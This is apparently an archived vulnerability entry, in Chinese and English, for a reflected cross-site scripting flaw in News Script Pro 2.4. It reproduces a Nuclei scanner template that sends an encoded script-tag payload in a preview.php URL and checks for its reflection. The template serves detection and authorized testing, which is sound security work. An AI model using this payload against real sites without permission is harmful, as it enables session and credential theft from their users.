---
title: 'news-script-xss: News Script Pro 2.4 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: News Script Pro
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/news-script-xss.yaml
biupoc_url: https://poc.biu.life/ti/45Ng3SKx2j7PjGcHij3HWr0layIkr7dbNcVTt5ZIJTyr-YQxYUIBvYPRutjoF3LOrTQtCVpFflZmrhTXVDy_qUUBCj8t9JT5Vg
references:
- https://vuldb.com/vuln/233289
- https://www.cve.org/CVERecord?id=CVE-2023-3537
- https://access.redhat.com/security/cve/cve-2023-3537
- https://github.com/ShadowHackrs/Nuclei-templates/blob/main/news-script-xss.yaml
- https://www.scribd.com/document/750003702/nykaa
---

# news-script-xss: News Script Pro 2.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/45Ng3SKx2j7PjGcHij3HWr0layIkr7dbNcVTt5ZIJTyr-YQxYUIBvYPRutjoF3LOrTQtCVpFflZmrhTXVDy_qUUBCj8t9JT5Vg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：News Script Pro
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.

## PoC

```yaml
id: news-script-xss

info:
  name: News Script Pro 2.4 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.
  reference:
    - https://www.exploitalert.com/view-details.html?id=39634
  classification:
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
  tags: newsscript,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/preview.php/mn71q%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3Ep15vr?cat_id=&p=2"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "News Script PHP Pro", "<script>alert(document.domain)</script>")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 200'
        condition: and
# digest: 490a00463044022079d21c595f07baf3116e5339ec84010b5b423b8a7121d664e1f20a6757af0d1d0220298ebbe050375234c3d6d2de8b0dbf8159f62647dc63bd7f48580091f2d2ff97:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_news-script-xss-news-script-pro-2-4-cross-site-scripting.yaml`](../../pocs/2025/2025_news-script-xss-news-script-pro-2-4-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/news-script-xss.yaml
- https://vuldb.com/vuln/233289
- https://www.cve.org/CVERecord?id=CVE-2023-3537
- https://access.redhat.com/security/cve/cve-2023-3537
- https://github.com/ShadowHackrs/Nuclei-templates/blob/main/news-script-xss.yaml
- https://www.scribd.com/document/750003702/nykaa
